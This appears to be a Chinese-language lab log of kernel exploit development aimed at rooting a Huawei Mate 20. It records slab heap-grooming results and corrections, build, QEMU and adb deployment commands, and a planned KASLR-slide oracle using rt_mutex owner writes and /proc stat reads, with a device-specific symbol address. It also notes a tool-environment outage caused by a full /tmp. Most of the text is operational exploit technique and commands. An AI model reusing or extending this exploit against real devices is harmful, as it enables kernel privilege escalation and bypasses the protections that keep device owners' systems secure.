# 2026-12-12 下半场进展与恢复清单

## 1. 固定几何 groom（真机配置）已在 QEMU 上成功丢弃目标 slab

日志：`work/logs/gl-dsym-r14.log`

```
[groom] pad: 34 child(ren), live child slot=1, to close its slab
[leak] S=0xffffffd9edb40000 slot=20/36
[reclaim] target slab frozen by pre[14] (slot=20) on cpu 2
[reclaim] DIAG after drain (target on node list): total_objects=1152 slabs=32 partial=14
[reclaim] pad released too (34 children)
[reclaim] tight spray: xattr=256
[reclaim] DIAG after drain: total_objects=1116 slabs=31 partial=13
```

`total_objects -36`、`slabs -1` ⇒ 丢弃成立。这一版**不读** `/proc/slabinfo`、
**不读** `/sys/kernel/slab/*`、**不读** `/proc/kallsyms`，即真机配置。

### 三处关键修正（均在 `GL_FIXED_GEOM` 分支）

1. **按泄漏槽位封块**：活子进程 B 的 mm 必须先把它那块 slab 填满，否则 `pre`/leaker
   会落进 B 的 slab，而 B 永远活着 ⇒ 那块 slab 永远不空 ⇒ 不丢弃（这也是真机重启的根因：
   `mm_b & ~0x7fff == S`）。垫片数量 = `36 - 1 - slot_b`，
   `slot_b = (mm_b & 0x7FFF) / 896`。
   **注意**：早先误写成 `mm_b & (31*1024)`（=0x7C00，会清掉低 10 位），已修正为 `0x7FFF`。
2. **prefill / drain**：`put_cpu_partial()` 只在链上已超过 `cpu_partial`(13) 时 drain，
   drain 才会把冻结页移进节点 partial 链。用压舱进程 `ballast[1+36*s]`（各属不同 slab）
   释放 13 个填满链，目标页的冻结成为第 14 次 push，再释放 1 个触发 drain。
3. **垫片也必须在放空窗口释放**：`gl-dsym-r13` 差 4 个对象就是没释放的垫片钉住了目标页。

## 2. 环境故障（当前阻塞）

从 15:58 起工具环境**无法派生任何进程**：

- `bash` → `cannot start "bash": UNKNOWN: unknown error, write`
- `grep`/`glob`（ripgrep）→ 启动失败
- `read` / `write` / `edit` 正常

疑似资源耗尽（进程/线程上限，或磁盘）。大件占用：
`update_full_base.zip` 4.9 GB、`work/ota/UPDATE.APP` 5.9 GB、`.toolchain` 约 1 GB。

## 3. 恢复后按顺序执行

```bash
pkill -f qemu-system-aarch64; pkill -f gl- ; df -h .; free -g; ulimit -u
# 建议删掉两个大件（所需产物已解出）：
rm -f update_full_base.zip work/ota/UPDATE.APP

cd ~/projects/mate20-root
make -C exploit build/ghostlock-probeq build/ghostlock-dsym    # 重新编译（含掩码修正）
# ① QEMU 验证：固定几何 + 堆地址写 + 读回，预期 WRITE-LANDED
TIMEOUT=1200 bash scripts/run-exploit.sh exploit/build/ghostlock-probeq gl-probeq-r10 1200 0xffffffc000000000,0xffffffc080000000
grep -a "pad:\|after drain\|WRITE-LANDED" work/logs/gl-probeq-r10.log
```

② ①通过后，再上真机（低风险：只写自己子进程的 `mm->total_vm`）：

```bash
make -C exploit build/ghostlock-devprobe
adb push exploit/build/ghostlock-devprobe /data/local/tmp/gl-devprobe
adb shell 'cd /data/local/tmp && chmod 755 gl-devprobe && ./gl-devprobe 0xffffffc000000000 0xffffffc080000000'
```

③ 真机 `WRITE-LANDED` 之后，才有资格谈 slide：用零符号写让内核把真实 task 指针
写进我们的页（`try_to_take_rt_mutex()` 的 `rt_mutex_set_owner(lock, task)`），
再用 `recv(MSG_PEEK)` 读回（`GL_CAPTURE_OWNER` 已实现），然后跑优先级 oracle：
`rt_mutex_setprio` 的 `min()` 把 `task->sched_class` 低 32 位写进 `task->prio`，
从 `/proc/<tid>/stat` 第 18 字段读回，`slide = 值 + 100 - fair_sched_class 链接低 32 位`。
`fair_sched_class`（本设备）= `0xffffff800a35af30`。

## 4. 环境已恢复（2026-12-12 18:29）

`/tmp` 是被塞满的（写入报 `Unknown system error -122` = EDQUOT 配额超限），工具每次
执行都要在 `/tmp` 落脚本，所以连 `bash` 都起不来。清空 `/tmp` 后恢复（`tmpfs 3.6G 0%`），
workspace 磁盘 143G 空闲。教训：QEMU 每轮会在 `/tmp` 生成 initramfs，跑多了要清理。

